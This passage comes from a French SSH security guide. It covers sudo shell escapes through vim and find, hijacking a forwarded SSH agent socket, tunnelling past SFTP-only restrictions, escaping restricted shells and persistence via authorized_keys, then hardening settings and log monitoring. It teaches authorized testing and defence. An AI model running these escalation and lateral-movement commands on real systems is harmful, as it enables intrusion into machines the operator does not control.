pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+My4gQWNjw6hzIFNTSDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjMzNCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+TGEgY2zDqSBvdXZyZSBsYSBzZXNzaW9uIGQndW4gdXRpbGlzYXRldXIgb3JkaW5haXJlPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIzNTMiIHgyPSIyODAiIHkyPSIzOTEiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSIzOTMiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNDMxIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj40LiBzdWRvIG1hbCBjb25maWd1csOpPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iNDU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5VbiBwcm9ncmFtbWUgaW5vZmZlbnNpZiB0b3VybmUgZW4gcm9vdDwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iNDc2IiB4Mj0iMjgwIiB5Mj0iNTE0IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iNTE2IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU1NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+NS4gUm9vdDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjU4MCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+Q2UgcHJvZ3JhbW1lIG91dnJlIHVuIHNoZWxsPC90ZXh0Pgo8L3N2Zz4K)

Une fois à l'intérieur, demandez à sudo ce que vous pouvez exécuter :

```bash
sudo -l

# Si vim est autorisé sans mot de passe
sudo vim -c ':!/bin/bash'

# Si find est autorisé sans mot de passe
sudo find /etc/passwd -exec /bin/bash \;
```

`vim` comme `find` peuvent lancer d'autres programmes. Si sudo les exécute en root, le shell qu'ils ouvrent est aussi root : `id` doit répondre `uid=0(root)`.

### Clés faibles et certificats

Une erreur d'OpenSSL sur Debian (CVE-2008-0166) produisait des clés prévisibles : elles sont peu nombreuses et rassemblées dans des archives publiques. Si vous trouvez l'une d'elles dans un vieux `authorized_keys`, la clé privée correspondante se télécharge déjà toute prête. Cela concerne surtout des systèmes très anciens et des équipements jamais mis à jour.

Certaines entreprises utilisent en revanche les **certificats SSH** : une clé signée par une autorité interne, valable pour certains utilisateurs. Si vous en trouvez un, lisez pour qui il est valable :

```bash
ssh-keygen -L -f user_key-cert.pub
ssh -o CertificateFile=user_key-cert.pub -i user_key user@server
```

La ligne `Principals` liste les utilisateurs avec lesquels vous pouvez entrer, `Valid` indique l'échéance. Celui qui vole la clé de l'autorité peut signer un certificat pour n'importe qui.

## Les vulnérabilités de SSH à vérifier

Les failles qui font entrer sans identifiants sont rares. Reconnaissez-les par la version et le programme, car « SSH » ne se limite pas à OpenSSH :

| Faille | Qui est touché | Ce que cela permet |
| --- | --- | --- |
| CVE-2024-6387 (regreSSHion) | OpenSSH de 8.5p1 à 9.7p1, sauf sur OpenBSD | Exécution de code en root sans authentification ; dépend du timing et demande énormément de tentatives |
| CVE-2024-3094 (xz) | xz 5.6.0 et 5.6.1, les archives publiées | Une porte dérobée insérée dans la bibliothèque `liblzma` |
| CVE-2025-32433 | Serveur SSH d'Erlang/OTP avant `27.3.3`, `26.2.5.11` et `25.3.2.20` | Commandes sans identifiants |
| CVE-2018-10933 | `libssh` avant 0.7.6 et 0.8.4 | Accès sans s'authentifier |
| CVE-2023-48795 (Terrapin) | OpenSSH avant 9.6 et d'autres | Un intermédiaire supprime des messages au début ; impact pratique faible |
| CVE-2023-38408 | `ssh-agent` avant 9.3p2 | Exécution de code sur le PC de celui qui transmet l'agent à un serveur hostile |

`libssh` et Erlang ne sont pas OpenSSH : vous les reconnaissez à la bannière. Lors d'un vrai test, regreSSHion se signale à partir de la version du paquet ; le tester sur un serveur en production occupe les connexions et peut empêcher les administrateurs de se connecter.

## Tunnels SSH et port forwarding : atteindre les services internes

Une session SSH peut transporter d'autres flux : c'est le **port forwarding**, le transfert de port. Pour qui administre, c'est pratique ; pour qui attaque, c'est du pivoting (utiliser une machine compromise pour atteindre les autres).

| Option | Où s'ouvre le port | Quand c'est utile |
| --- | --- | --- |
| `-L` | Sur votre PC | Un service précis que seul le serveur voit |
| `-R` | Sur le serveur | Rediriger vers votre PC ceux qui se connectent au serveur |
| `-D` | Sur votre PC, en proxy SOCKS | Tout le réseau interne |
| `-J` | Nulle part | Passer par un serveur relais pour atteindre un autre |

```bash
# Local : le panneau web sur le port 8080 du serveur s'ouvre sur votre PC
ssh -N -L 8080:localhost:8080 user@server

# Distant : le port 9000 du serveur aboutit au port 22 de votre PC
ssh -N -R 9000:localhost:22 user@server

# Dynamique : proxy SOCKS sur le port 1080
ssh -N -D 1080 user@server
proxychains nmap -sT -Pn <INTERNAL_IP>

# Rebond : via le premier serveur jusqu'au second
ssh -J user@bastion user@internal
```

`-N` n'ouvre pas le terminal, `-f` envoie tout en arrière-plan. Avec `-L`, `localhost` est vu depuis le serveur, pas depuis vous : c'est l'erreur la plus fréquente. Le proxy SOCKS ne laisse passer que les connexions TCP complètes, donc avec Nmap il faut `-sT` et `-Pn`, et le scan est lent. Le port ouvert avec `-R` ne répond que depuis le serveur lui-même, à moins que la personne qui le gère ait activé `GatewayPorts`.

Il existe aussi un vrai VPN avec `-w`, mais il faut `PermitTunnel` sur le serveur, qui est désactivé par défaut.

### SSHFS : ouvrir un dossier distant comme s'il était le vôtre

**SSHFS** monte un dossier du serveur dans un dossier de votre ordinateur, en passant par SSH. Vous n'installez rien sur le serveur : il suffit qu'il accepte SFTP.

```bash
sudo apt install sshfs
mkdir -p ~/mnt

sshfs user@server:/remote/dir ~/mnt

# Quand vous avez fini
fusermount3 -u ~/mnt
```

Dans un test autorisé, c'est pratique pour chercher mots de passe et clés avec les outils de votre PC. En défense, rappelez-vous qu'un utilisateur limité à SFTP peut quand même lire tout ce que ses permissions lui laissent voir.

### Un utilisateur « SFTP seulement » peut ouvrir des tunnels

Beaucoup de serveurs donnent aux clients un utilisateur qui peut seulement transférer des fichiers, avec `ForceCommand internal-sftp`. Dans notre laboratoire, une commande normale est refusée :

```text
This service allows sftp connections only.
```

Pourtant, avec ce même utilisateur, `ssh -N -L 9000:localhost:8080 user@server` a ouvert le panneau interne. `ForceCommand` bloque les commandes, pas les tunnels. Lorsque vous trouvez lors d'un test des identifiants « inutiles » parce qu'ils ne donnent droit qu'à SFTP, essayez cela avant de les écarter.

### Sortir d'un shell restreint

Parfois vous entrez et ne pouvez utiliser que quelques commandes, car l'utilisateur a un shell restreint. Demandez-en un autre au moment de la connexion :

```bash
ssh user@server -t /bin/sh
ssh user@server -t "bash --noprofile"
```

La seconde option évite les fichiers de démarrage, où se trouve souvent le blocage. Cela ne marche pas si la limite est imposée par le serveur avec `ForceCommand`.

## Voler la session : agent, clés ajoutées et Kerberos

L'agent SSH garde en mémoire les clés déjà ouvertes. Avec `ssh -A`, un administrateur l'emmène avec lui sur le serveur pour rebondir vers le suivant. Celui qui est root sur ce serveur peut s'en servir tant que la session reste ouverte, sans jamais voir la clé :

```bash
# En root sur le serveur compromis
ls -l /tmp/ssh-*/agent.*
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh user@server
```

`ssh-add -l` liste les clés chargées. La dernière ligne ouvre une session sur une autre machine avec l'identité de l'administrateur. Les versions récentes peuvent placer le fichier de l'agent dans `~/.ssh/agent`. Si l'administrateur utilise `-J` au lieu de `-A`, il ne reste rien à voler sur le serveur intermédiaire.

Pour revenir plus tard, il suffit d'une ligne de plus dans `~/.ssh/authorized_keys` : votre clé publique. Changer le mot de passe de l'utilisateur ne la supprime pas. Lors d'un test, cela ne se fait que si les accords le prévoient ; on le note et on le retire à la fin.

Dans les réseaux Windows avec des machines Linux jointes au domaine, SSH peut accepter Kerberos (le système de tickets d'Active Directory). Avec un ticket valide, le mot de passe n'est plus nécessaire :

```bash
kinit <user>
ssh -o GSSAPIAuthentication=yes <user>@<host.fqdn>
```

Il faut le nom complet de la machine, pas son adresse IP, et l'horloge synchronisée avec le contrôleur de domaine.

## Défendre SSH : configuration, contrôles et journaux

La mesure la plus efficace est de fermer l'accès par mot de passe, ce qui supprime d'un coup le brute force, le spraying et les identifiants d'usine. Vérifiez d'abord que vous entrez avec la clé, et gardez ouverte la session actuelle pendant vos essais. Ensuite, dans un fichier placé dans `/etc/ssh/sshd_config.d/` :

```text
PermitRootLogin no
PubkeyAuthentication yes
PasswordAuthentication no
KbdInteractiveAuthentication no
AllowUsers admin deploy
MaxAuthTries 3
LogLevel VERBOSE
```

Remplacez `admin deploy` par vos utilisateurs : ceux qui ne sont pas dans la liste n'ont plus accès. Si vous utilisez un second facteur avec code, gardez `KbdInteractiveAuthentication` activé et demandez les deux avec `AuthenticationMethods publickey,keyboard-interactive`.

> **Le piège d'Ubuntu.** Pour la plupart des options, OpenSSH retient la **première** valeur lue, et les fichiers dans `sshd_config.d` sont lus avant `sshd_config`. Si l'on y trouve `PasswordAuthentication yes` (sur beaucoup de serveurs cloud, c'est `50-cloud-init.conf` qui le place), votre `no` dans le fichier principal ne compte pas. Dans notre laboratoire, c'est ce qui s'est passé.

Ne vous fiez donc pas au fichier : demandez au serveur ce qu'il utilise réellement.

```bash
sudo sshd -t
sudo sshd -T | grep -i passwordauthentication
sudo systemctl restart ssh.service
```

Si la seconde ligne répond `passwordauthentication yes`, cherchez le fichier qui vient en premier.

### Fermer les tunnels et les clés trop puissantes

- **Utilisateurs SFTP** : ajoutez `DisableForwarding yes` à côté de `ForceCommand internal-sftp`, ainsi les tunnels disparaissent aussi.
- **Clés des scripts** : devant la clé, dans `authorized_keys`, écrivez `restrict` suivi de la commande autorisée, par exemple `command="/usr/local/bin/backup.sh",restrict`. Celui qui la vole ne peut lancer que celle-là : en laboratoire, même le tunnel a été refusé.
- **Agent** : utilisez `-J` au lieu de `-A` et mettez `AllowAgentForwarding no` là où ce n'est pas nécessaire.
- **Tunnels pour tous les autres** : `AllowTcpForwarding no` aide peu si l'utilisateur a un shell, car il peut apporter son propre programme.

### Que surveiller dans les journaux

Sous Ubuntu, les messages arrivent dans le journal système :

```bash
sudo journalctl -fu ssh.service
```

```text
Failed password for lab from 127.0.0.1 port 54758 ssh2
Accepted password for lab from 127.0.0.1 port 54774 ssh2
Accepted publickey for lab from 127.0.0.1 port 38164 ssh2: ED25519 SHA256:kT0WRqwAiV/Uasw+RD3ADV2NlVl9kRPIRwsqbMU7+mg
```

- **Beaucoup de `Failed password` suivis d'un `Accepted`** depuis la même adresse : cela peut être un brute force réussi, ou un utilisateur qui a fait des fautes de frappe. Regardez l'adresse, l'heure et la quantité, et tant que vous ne l'avez pas écarté, considérez le compte comme compromis.
- **`Accepted publickey` avec une empreinte que vous ne connaissez pas** : comparez-la avec `ssh-keygen -l -f` dans les clés autorisées. Une clé de plus, c'est une porte laissée ouverte.
- **Une seule adresse contre beaucoup d'utilisateurs** : c'est du spraying, et les blocages par compte ne l'arrêtent pas.

Fail2ban lit ces messages et bloque ceux qui insistent. Il est utile sur les serveurs qui doivent garder les mots de passe, ou qui ont un OpenSSH sans PerSourcePenalties. Déplacer SSH sur un autre port réduit le bruit des bots, mais un scan complet le retrouve : voyez-y une mesure de propreté, pas une défense. Il vaut mieux que le port 22 ne soit accessible que depuis le VPN ou depuis des adresses connues.

## Questions fréquentes sur SSH

### Quel est le port par défaut de SSH ?

Le 22, en TCP. Le 2222 est le choix le plus courant quand on le déplace : on utilise `ssh -p 2222 user@server`. Si un autre port répond avec `SSH-2.0`, c'est du SSH aussi.

### Quel bon programme SSH choisir sous Windows ?

Celui déjà inclus : ouvrez PowerShell et tapez `ssh`. PuTTY et Bitvise servent si vous préférez une interface graphique ou si vous voulez enregistrer les connexions d'un clic. PuTTY utilise son propre format de clés, avec l'extension `.ppk`.

### Comment copier un fichier avec SSH ?

Avec `scp` : d'abord le fichier, puis la destination, comme dans `scp report.txt user@TARGET_IP:/tmp/`. Pour un dossier, ajoutez `-r`. SFTP fait le même travail de façon interactive et utilise le même port et les mêmes identifiants.

### Peut-on utiliser SSH depuis le téléphone ?

Oui, avec une application qui fait office de client. Sous Android il y a Termux : installez le paquet `openssh` et tapez `ssh user@server`, comme sur l'ordinateur. Sur iPhone et iPad il faut une application avec client SSH. L'inverse, c'est-à-dire entrer dans un iPhone avec SSH, n'est pas prévu par Apple : cela ne marche que sur les téléphones jailbreakés (les protections d'iOS retirées).

### Pourquoi « Permission denied (publickey) » ?

Le serveur n'accepte que les clés et aucune des vôtres ne convient. Vérifiez le nom d'utilisateur, la clé indiquée avec `-i` et les permissions de `authorized_keys`. Avec `ssh -v user@server`, vous voyez quelles clés le client essaie.

### Pourquoi « Connection refused » ?

Le serveur est joignable, mais personne n'écoute sur ce port : SSH est éteint, il écoute sur un autre port, ou un pare-feu refuse. Sur le serveur, vérifiez avec `sudo systemctl status ssh.service`, puis réessayez avec le bon port et `-p`. Si en revanche la commande reste bloquée puis expire, en général, un pare-feu ignore les paquets ou l'adresse est fausse.

### SSH est-il sûr si le port 22 est sur Internet ?

Le risque baisse beaucoup s'il n'accepte que les clés, s'il est à jour et si root ne peut pas entrer directement, mais un service exposé reste une cible. Si vous le pouvez, ne le laissez joindre que depuis un VPN. Avec les mots de passe activés, il recevra en permanence des tentatives automatiques, et un seul compte faible suffit à perdre le serveur.

## Sources

- [OpenSSH: Security](https://www.openssh.com/security.html)
- [OpenSSH server - Ubuntu Server documentation](https://documentation.ubuntu.com/server/how-to/security/openssh-server/)
- [Get started with OpenSSH Server for Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_install_firstuse)
